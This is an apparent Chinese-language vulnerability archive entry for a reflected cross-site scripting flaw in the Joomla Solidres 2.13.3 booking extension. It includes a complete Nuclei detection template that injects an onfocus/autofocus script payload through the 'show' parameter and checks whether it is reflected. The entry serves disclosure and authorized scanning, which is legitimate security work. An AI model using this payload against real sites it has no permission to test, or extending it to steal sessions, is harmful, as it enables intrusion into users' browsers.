---
title: 'joomla-solidres-xss: Joomla Solidres 2.13.3 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: joomla
product: Joomla Solidres
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-solidres-xss.yaml
biupoc_url: https://poc.biu.life/ti/TswViapcBs5dsaL1_2GC6VTO8iI9gwM-lIo-z8DAJdy4ywBmyN-ztzxxAJod526iiF2a_V8TemzDeMQ8mZbQfI4s-l0Q92LbAFzMkaQ9_REo
references:
- https://nvd.nist.gov/vuln/detail/CVE-2023-54363
- https://www.exploit-db.com/exploits/51638
- https://github.com/advisories/GHSA-63jc-q38q-j7qg
- https://www.solidres.com/forum/report-bugs/12031-resolved-vulnerability-joomla-solidres-2-13-3-reflected-xss
- https://extensions.joomla.org/vulnerable-extensions/resolved/solidres-2-13-3-xss-cross-site-scripting/
- https://www.vulncheck.com/advisories/joomla-solidres-reflected-xss-via-multiple-parameters
- https://www.sentinelone.com/vulnerability-database/cve-2023-54363/
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_solidres_xss/
---

# joomla-solidres-xss: Joomla Solidres 2.13.3 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TswViapcBs5dsaL1_2GC6VTO8iI9gwM-lIo-z8DAJdy4ywBmyN-ztzxxAJod526iiF2a_V8TemzDeMQ8mZbQfI4s-l0Q92LbAFzMkaQ9_REo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Joomla Solidres
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Joomla extension for Solidres - Online Booking System & Reservation Software is vulnerable to XSS in GET parameter 'show'.

## PoC

```yaml
id: joomla-solidres-xss

info:
  name: Joomla Solidres 2.13.3 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Joomla extension for Solidres - Online Booking System & Reservation Software is vulnerable to XSS in GET parameter 'show'.
  reference:
    - https://www.exploit-db.com/exploits/51638
    - https://cxsecurity.com/issue/WLB-2023070080
    - https://cyberlegion.io/joomla-solidres-2-13-3-cross-site-scripting/
  classification:
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 1
  tags: xss,joomla,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/joomla/greenery_hub/index.php/en/hotels/reservations?location=d2tff&task=hub.search&ordering=score&direction=desc&type_id=0&show=db8ck%22onfocus=%22confirm(document.domain)%22autofocus=%22xwu0k"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'onfocus="confirm(document.domain)"autofocus'
          - 'com_solidres'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008fa7e7057a6741086737376d4d944bc2ab7775c552e3213dc0f7041b470eb4cc02204388125ada4cc544f2e7ee121254432239d0885de3fe450863723c91fae0a624:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_joomla-solidres-xss-joomla-solidres-2-13-3-cross-site-scripting.yaml`](../../pocs/2025/2025_joomla-solidres-xss-joomla-solidres-2-13-3-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/joomla/joomla-solidres-xss.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2023-54363
- https://www.exploit-db.com/exploits/51638
- https://github.com/advisories/GHSA-63jc-q38q-j7qg
- https://www.solidres.com/forum/report-bugs/12031-resolved-vulnerability-joomla-solidres-2-13-3-reflected-xss
- https://extensions.joomla.org/vulnerable-extensions/resolved/solidres-2-13-3-xss-cross-site-scripting/
- https://www.vulncheck.com/advisories/joomla-solidres-reflected-xss-via-multiple-parameters
- https://www.sentinelone.com/vulnerability-database/cve-2023-54363/
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_solidres_xss/
